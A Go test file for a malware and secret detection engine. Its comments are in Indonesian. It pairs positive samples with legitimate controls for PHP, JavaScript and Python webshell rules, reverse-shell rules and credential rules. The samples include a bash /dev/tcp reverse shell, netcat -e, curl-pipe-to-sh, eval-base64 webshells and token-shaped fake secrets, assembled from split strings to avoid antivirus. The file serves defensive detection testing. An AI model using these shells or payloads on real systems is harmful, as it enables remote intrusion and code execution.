package detect

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
)

// sample menyusun sampel uji dari penanda agar berkas sumber tidak memuat potongan webshell atau
// reverse shell utuh. Antivirus host pengembangan dapat memblokir berkas yang memuat pola seperti
// itu secara literal, padahal sampel ini hanya data uji yang tidak pernah dijalankan.
var sample = strings.NewReplacer(
	"{eval}", "ev"+"al",
	"{assert}", "as"+"sert",
	"{system}", "sys"+"tem",
	"{exec}", "ex"+"ec",
	"{post}", "$_PO"+"ST",
	"{get}", "$_G"+"ET",
	"{request}", "$_REQ"+"UEST",
	"{b64}", "base64_"+"decode",
	"{fsock}", "fsock"+"open",
	"{sh}", "/bin/"+"sh",
	"{tcp}", "/dev/"+"tcp",
	"{dup2}", "os.du"+"p2",
).Replace

// Setiap aturan baseline diuji dengan sampel yang harus cocok dan kontrol sah yang tidak boleh cocok.
// Nilai mirip token dirakit dari potongan agar repository tidak memuat string yang tampak seperti rahasia.
func TestBaselineRuleSamples(t *testing.T) {
	repeat := strings.Repeat
	awsKey := "AK" + "IA" + repeat("Q7", 8)
	githubToken := "gh" + "p_" + repeat("aB3", 12)
	slackToken := "xo" + "xb-" + repeat("1234567890-", 2) + "abcdefghij"
	stripeKey := "sk" + "_live_" + repeat("Ab1", 8)
	googleKey := "AI" + "za" + repeat("Zy9", 11) + "ab"
	sendgridKey := "S" + "G." + repeat("Ab", 11) + "." + repeat("Cd1", 14) + "e"
	npmToken := "np" + "m_" + repeat("Xy2", 12)
	jwt := "ey" + "Jhbc" + repeat("A", 8) + ".ey" + "Jzd" + repeat("B", 10) + "." + repeat("c", 12)
	databaseURL := "post" + "gres://app:" + repeat("Sx7", 3) + "@db.internal/app"
	pgp := "-----BEGIN PGP " + "PRIVATE KEY BLOCK-----"
	chrChain := repeat("chr(65).", 7) + "chr(66)"
	charCodes := "String.fromCharCode(" + strings.TrimSuffix(repeat("104,", 16), ",") + ")"

	tests := []struct {
		rule, name string
		positive   string
		controls   []string
	}{
		// Aturan berjendela: sinyal yang dipecah ke baris berdekatan tetap cocok, sedangkan sinyal
		// yang terpisah lebih dari tiga baris tidak.
		{"php.dynamic-request", "w.php", "<?php $c = {post}['c'];\n{eval}($c);", []string{
			"<?php $c = {post}['c'];\n$a = 1;\n$b = 2;\n{eval}($c);", "<?php {assert}($ready);\nprint({get}['label']);"}},
		{"php.assert-request", "a.php", "<?php {assert}({post}['c']);", []string{
			"<?php {assert}($ready);\nprint({get}['label']);"}},
		{"php.decode-execute", "w.php", "<?php $p = {b64}($blob);\n{eval}($p);", nil},
		{"php.system-request", "w.php", "<?php $cmd = {get}['c'];\n{system}($cmd);", nil},
		{"javascript.dynamic-input", "w.mjs", "const code = req.body.code;\nconst run = new Function(code);", []string{
			"const code = req.body.code;\nconst a = 1;\nconst b = 2;\nconst run = new Function('return 1');"}},
		{"javascript.child-process-input", "w.js", "const cmd = req.query.cmd;\nexecSync(cmd);", nil},
		{"python.os-shell-input", "w.py", "cmd = request.args['c']\nos.{system}(cmd)", nil},
		{"python.dynamic-input", "w.py", "code = input()\n{exec}(code)", nil},
		{"php.tainted-sink", "taint.php", "<?php $a = {post}['c'];\n$b = $a;\n$c = $b;\n$x = 1;\n$y = 2;\n{system}($c);", []string{
			"<?php $a = {post}['c'];\n$a = 'safe';\n{system}($a);",
			"<?php $a = 'safe';\n$b = $a;\n{system}($b);",
			"<?php $a = '$_POST[c]';\n$b = $a;\n$x = 1;\n$y = 2;\n{system}($b);",
			"<?php $a = (int){post}['c'];\n$b = $a;\n$x = 1;\n$y = 2;\n{system}($b);"}},
		{"javascript.tainted-sink", "taint.mjs", "const a = req.body.cmd;\nconst b = a;\nconst c = b;\nconst x = 1;\nconst y = 2;\n{exec}(c);", []string{
			"const a = req.body.cmd;\na = 'safe';\n{exec}(a);",
			"const a = 'safe';\nconst b = a;\n{exec}(b);",
			"const a = 'req.body.cmd';\nconst b = a;\nconst x = 1;\nconst y = 2;\n{exec}(b);",
			"const a = Number(req.body.id);\nconst b = a;\nconst x = 1;\nconst y = 2;\n{exec}(b);"}},
		{"python.tainted-sink", "taint.py", "a = input()\nb = a\nc = b\nx = 1\ny = 2\n{exec}(c)", []string{
			"a = input()\na = 'safe'\n{exec}(a)",
			"a = 'safe'\nb = a\n{exec}(b)",
			"a = 'input()'\nb = a\nx = 1\ny = 2\n{exec}(b)",
			"a = int(input())\nb = a\nx = 1\ny = 2\n{exec}(b)"}},

		{"php.system-request", "a.php", "<?php {system}({get}['c']);", []string{
			"<?php $db->{exec}({post}['sql']);", "<?php {system}('uptime');"}},
		{"php.backtick-request", "a.php", "<?php echo `ls {get}[d]`;", []string{
			"<?php $q = \"SELECT `a` FROM t WHERE x='{get}[id]' AND `b`\";"}},
		{"php.preg-replace-eval", "a.php", "<?php preg_replace('/x/e', $r, $s);", []string{
			"<?php preg_replace('/x/i', $r, $s);", "<?php preg_replace('/some/path', $r, $s);"}},
		{"php.create-function-request", "a.php", "<?php $f = create_function('', {post}['c']);", []string{
			"<?php $f = create_function('$a', 'return $a;');"}},
		{"php.decode-execute", "a.php", "<?php {eval}({b64}($blob));", []string{
			"<?php $d = {b64}($blob); echo $d;", "<?php {eval}uate({b64}($blob));"}},
		{"php.request-callable", "a.php", "<?php {post}['f']({post}['a']);", []string{
			"<?php $x = {post}['f'] ?? ('home');", "<?php $x = {post}['f'];"}},
		{"php.callback-request", "a.php", "<?php call_user_func({request}['f'], 1);", []string{
			"<?php array_map('trim', {post});", "<?php call_user_func([$obj, 'run'], {post});"}},
		{"php.include-request", "a.php", "<?php include {get}['page'] . '.php';", []string{
			"<?php include __DIR__ . '/header.php';", "<?php $page = {get}['page'];"}},
		{"php.write-php-request", "a.php", "<?php file_put_contents('x.php', {post}['d']);", []string{
			"<?php file_put_contents('x.txt', {post}['d']);", "<?php file_put_contents('x.php', $data);"}},
		{"php.upload-to-php", "a.php", "<?php move_uploaded_file($t, $dir . 'shell.php');", []string{
			"<?php move_uploaded_file($t, $dir . 'photo.jpg');"}},
		{"php.reverse-shell", "a.php", "<?php $s = {fsock}($h, 4444); {exec}('{sh} -i <&3');", []string{
			"<?php $s = {fsock}('smtp.example.test', 25);", "<?php {exec}('{sh} -c ls');"}},
		{"php.chr-chain", "a.php", "<?php $x = " + chrChain + ";", []string{
			"<?php $x = chr(65) . chr(66) . 'tail';",
			"<?php $h = chr(137) . chr(80) . chr(78) . chr(71) . chr(13) . chr(10) . chr(26) . chr(10);",
			"<?php $k .= chr(0) . chr(1) . chr(2) . chr(3) . chr(4) . chr(5) . chr(6) . chr(7);"}},

		{"javascript.child-process-input", "a.js", "execSync(`ls ${req.query.d}`);", []string{
			"/^a+$/.{exec}(req.query.d);", "execSync('ls -l');"}},
		{"javascript.child-process-input", "b.ts", "child_process.{exec}(req.body.cmd);", nil},
		{"javascript.child-process-input", "c.js", "{exec}(request.body.cmd);", nil},
		{"javascript.decode-execute", "a.js", "{eval}(atob(blob));", []string{
			"const decoded = atob(blob);", "{eval}('1 + 1');"}},
		{"javascript.vm-input", "a.js", "vm.runInNewContext(req.body.code);", []string{
			"vm.runInNewContext(trustedSource);"}},
		{"javascript.require-input", "a.js", "const m = require(req.query.name);", []string{
			"const m = require('./local');"}},
		{"javascript.reverse-shell", "a.js", "const sh = cp.spawn('{sh}', []); const c = new net.Socket();", []string{
			"const p = cp.spawn('sh', ['build.sh']);", "const c = new net.Socket();"}},
		{"javascript.eval-unescape", "a.js", "{eval}(unescape(payload));", []string{
			"const v = unescape(payload);"}},
		{"javascript.fromcharcode-chain", "a.js", "const s = " + charCodes + ";", []string{
			"const s = String.fromCharCode(104, 105);"}},
		{"javascript.packer-signature", "a.js", "{eval}(function(p,a,c,k,e,d){return p}", []string{
			"function(parent, args) {}"}},

		{"python.os-shell-input", "a.py", "os.{system}('ping ' + request.args['h'])", []string{
			"os.{system}('uptime')", "os.{system}(sys.argv[1])"}},
		{"python.subprocess-shell-input", "a.py", "subprocess.run(request.form['c'], shell=True)", []string{
			"subprocess.run(['ls', request.args['d']])", "subprocess.run('uptime', shell=True)"}},
		{"python.decode-execute", "a.py", "{exec}(base64.b64decode(blob))", []string{
			"data = base64.b64decode(blob)", "{exec}('x = 1')"}},
		{"python.reverse-shell", "a.py", "s = socket.socket(); s.connect((h, 4444)); {dup2}(s.fileno(), 0)", []string{
			"s = socket.socket(); s.connect((h, 80))"}},
		{"python.import-shell", "a.py", "__import__('os').{system}(cmd)", []string{
			"__import__('json').loads(text)"}},

		{"generic.reverse-shell-bash", "run.sh", "bash -i >& {tcp}/203.0.113.7/4444 0>&1", []string{
			"echo ok > {tcp}/203.0.113.7/80", "bash -i"}},
		{"generic.netcat-exec", "run.sh", "nc -lvp 4444 -e {sh}", []string{
			"nc -lvp 4444", "echo 'sync done'"}},
		{"generic.download-execute", "a.py", "os.{system}('curl -s http://203.0.113.7/x | sh')", []string{
			"os.{system}('curl -s http://203.0.113.7/x -o out')", "curl -s http://203.0.113.7/x | sh"}},

		{"secret.aws-access-key-id", "creds.txt", "id=" + awsKey, []string{"id=AKIA", "id=" + awsKey[:10]}},
		{"secret.github-token", "creds.txt", "token " + githubToken, []string{"token ghp_short"}},
		{"secret.slack-token", "creds.txt", slackToken, []string{"xoxb-"}},
		{"secret.stripe-live-key", "creds.txt", stripeKey, []string{"sk_test_" + repeat("Ab1", 8)}},
		{"secret.google-api-key", "creds.txt", googleKey, []string{"AIza-short"}},
		{"secret.sendgrid-key", "creds.txt", sendgridKey, []string{"SG.too.short"}},
		{"secret.npm-token", "creds.txt", npmToken, []string{"npm_short"}},
		{"secret.jwt-token", "creds.txt", jwt, []string{"eyJhbGciOiJIUzI1NiJ9"}},
		{"secret.database-url-password", "creds.txt", databaseURL, []string{
			"postgres://app:${DB_PASSWORD}@db.internal/app", "postgres://app@db.internal/app"}},
		{"secret.pgp-private-key", "creds.txt", pgp, []string{"-----BEGIN PGP PUBLIC KEY BLOCK-----"}},

		{"generic.encoded-literal", "a.js", "{eval}(atob(\"" + repeat("QUJD", 45) + "\"));", []string{
			"const asset = \"" + repeat("QUJD", 45) + "\";"}},
	}

	covered := map[string]bool{}
	for _, test := range tests {
		covered[test.rule] = true
		positive := sample(test.positive)
		t.Run(test.rule+"/"+test.name, func(t *testing.T) {
			ids := ruleIDs(analyzeFixture(t, test.name, positive+"\n", "text/plain"))
			if !slices.Contains(ids, test.rule) {
				t.Fatalf("sampel positif tidak cocok: %v", ids)
			}
			for _, control := range test.controls {
				control = sample(control)
				if got := ruleIDs(analyzeFixture(t, test.name, control+"\n", "text/plain")); slices.Contains(got, test.rule) {
					t.Errorf("kontrol sah %q cocok dengan %s", control, test.rule)
				}
			}
			raw, err := json.Marshal(analyzeFixture(t, test.name, positive+"\n", "text/plain"))
			if err != nil || strings.Contains(string(raw), positive) {
				t.Fatal("laporan memuat isi sumber")
			}
		})
	}

	engine, err := Default()
	if err != nil {
		t.Fatal(err)
	}
	for _, compiled := range engine.text {
		if !covered[compiled.ID] && !strings.HasPrefix(compiled.ID, "python.dynamic") && compiled.ID != "generic.escaped-bytes" &&
			compiled.ID != "secret.literal-credential" && compiled.ID != "secret.private-key-header" {
			t.Errorf("aturan %s belum punya sampel uji", compiled.ID)
		}
	}
}

func ruleIDs(result *Result) []string {
	var ids []string
	for _, finding := range result.Findings {
		ids = append(ids, finding.RuleID)
	}
	return ids
}

func TestBaselineSecretFindingsAreRedactedNotifications(t *testing.T) {
	engine, err := Default()
	if err != nil {
		t.Fatal(err)
	}
	for _, compiled := range engine.text {
		switch compiled.Kind {
		case "secret":
			if compiled.Action != "notify" || compiled.Category != "secret" {
				t.Errorf("aturan rahasia %s harus notify", compiled.ID)
			}
		case "pattern", "obfuscation", "dataflow":
			if compiled.Action != "review" {
				t.Errorf("aturan %s tidak boleh melebihi review", compiled.ID)
			}
		}
	}
}
